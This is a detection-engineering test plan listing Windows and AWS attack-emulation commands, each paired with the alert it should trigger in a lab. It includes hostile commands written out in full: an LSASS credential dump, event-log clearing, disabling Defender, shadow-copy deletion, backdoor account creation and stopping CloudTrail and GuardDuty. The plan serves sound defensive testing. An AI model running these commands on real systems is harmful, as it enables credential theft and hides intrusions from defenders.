# Test Plan

Every detection is proven by emulating the technique in the lab and confirming the alert fires.
Run each test, fill in **Result**, **Alert time**, and **Notes**, and save the screenshot to `screenshots/` with the listed name.

> Run these only in your own isolated lab VMs and your own lab AWS account.

| ID | Technique | Emulation source | Command / action | Expected alert | Screenshot | Result | Alert time | Notes |
|---|---|---|---|---|---|---|---|---|
| DET-001 | T1059.001 | Atomic Red Team T1059.001 | `powershell.exe -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACIAZABlAHQAZQBjAHQAaQBvAG4AIAB0AGUAcwB0ACIA` | PowerShell Executed With Encoded Command | `det-001-alert.png` | ☐ Pass ☐ Fail | | |
| DET-002 | T1003.001 | Atomic Red Team T1003.001 | `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass_pid> C:\Temp\lsass.dmp full` | Suspicious Access to LSASS Memory | `det-002-alert.png` | ☐ Pass ☐ Fail | | |
| DET-003 | T1136.001 | Atomic Red Team T1136.001 | `net user labtest P@ssw0rd!2026 /add` | New Local or Domain User Account Created | `det-003-alert.png` | ☐ Pass ☐ Fail | | |
| DET-004 | T1098 | Atomic Red Team T1098 | `net localgroup administrators labtest /add` | User Added to Privileged Group | `det-004-alert.png` | ☐ Pass ☐ Fail | | |
| DET-005 | T1110.001 | Atomic Red Team T1110.001 | `for /L %i in (1,1,6) do net use \\DC01\IPC$ /user:CORP\gkim WrongPass%i` | Account Locked Out (Possible Password Guessing) | `det-005-alert.png` | ☐ Pass ☐ Fail | | |
| DET-006 | T1053.005 | Atomic Red Team T1053.005 | `schtasks /create /tn LabTask /tr calc.exe /sc onlogon` | Scheduled Task Created via Command Line | `det-006-alert.png` | ☐ Pass ☐ Fail | | |
| DET-007 | T1547.001 | Atomic Red Team T1547.001 | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabRun /t REG_SZ /d "C:\Users\Public\lab.exe" /f` | Registry Run Key Persistence | `det-007-alert.png` | ☐ Pass ☐ Fail | | |
| DET-008 | T1070.001 | Atomic Red Team T1070.001 | `wevtutil cl Security` | Windows Security Event Log Cleared | `det-008-alert.png` | ☐ Pass ☐ Fail | | |
| DET-009 | T1562.001 | Atomic Red Team T1562.001 (Disable Windows Defender) | `powershell Set-MpPreference -DisableRealtimeMonitoring $true` | Microsoft Defender Real-Time Protection Disabled | `det-009-alert.png` | ☐ Pass ☐ Fail | | |
| DET-010 | T1105 | Atomic Red Team T1105 | `certutil.exe -urlcache -split -f https://example.com C:\Temp\test.txt` | Certutil Used to Download a File | `det-010-alert.png` | ☐ Pass ☐ Fail | | |
| DET-011 | T1087.002 | Atomic Red Team T1087.002 | `net group "domain admins" /domain` | Domain Admin Group Discovery | `det-011-alert.png` | ☐ Pass ☐ Fail | | |
| DET-012 | T1021.001 | Manual (RDP logon) | `mstsc /v:CLIENT01  (log on with a domain user)` | Remote Desktop Logon | `det-012-alert.png` | ☐ Pass ☐ Fail | | |
| DET-013 | T1490 | Atomic Red Team T1490 | `vssadmin delete shadows /all /quiet` | Volume Shadow Copies Deleted | `det-013-alert.png` | ☐ Pass ☐ Fail | | |
| DET-014 | T1218.011 | Atomic Red Team T1218.011 | `rundll32.exe C:\Users\Public\test.dll,DllMain` | Rundll32 Loading a DLL From a User-Writable Path | `det-014-alert.png` | ☐ Pass ☐ Fail | | |
| DET-015 | T1562.008 | Stratus Red Team aws.defense-evasion.cloudtrail-stop | `aws cloudtrail stop-logging --name lab-trail` | AWS CloudTrail Logging Stopped or Deleted | `det-015-alert.png` | ☐ Pass ☐ Fail | | |
| DET-016 | T1078.004 | Manual (root login in a lab account) | `Sign in to the lab account console as root` | AWS Root Account Console Login | `det-016-alert.png` | ☐ Pass ☐ Fail | | |
| DET-017 | T1110 | Manual (failed logins in a lab account) | `Attempt 5 console logins with a wrong password` | AWS Console Login Failure | `det-017-alert.png` | ☐ Pass ☐ Fail | | |
| DET-018 | T1098.001 | Stratus Red Team aws.persistence.iam-backdoor-user | `aws iam create-access-key --user-name lab-user` | IAM Access Key Created | `det-018-alert.png` | ☐ Pass ☐ Fail | | |
| DET-019 | T1136.003 | Stratus Red Team aws.persistence.iam-create-user-login-profile | `aws iam create-user --user-name lab-backdoor` | New IAM User Created | `det-019-alert.png` | ☐ Pass ☐ Fail | | |
| DET-020 | T1562.001 | Manual (AWS CLI) | `aws guardduty delete-detector --detector-id <id>` | GuardDuty Detector Deleted or Disabled | `det-020-alert.png` | ☐ Pass ☐ Fail | | |
| DET-021 | T1530 | Stratus Red Team aws.exfiltration.s3-backdoor-bucket-policy | `aws s3api delete-public-access-block --bucket lab-bucket` | S3 Public Access Block Removed or Bucket Made Public | `det-021-alert.png` | ☐ Pass ☐ Fail | | |
| DET-022 | T1580 | Stratus Red Team aws.discovery.ec2-enumerate-from-instance | `aws iam get-account-authorization-details > /dev/null` | Cloud Infrastructure Discovery From a New Principal | `det-022-alert.png` | ☐ Pass ☐ Fail | | |

## Tuning log

Record every false positive you see and what you changed.

| Date | ID | False positive seen | Change made | Rule version |
|---|---|---|---|---|
| | | | | |
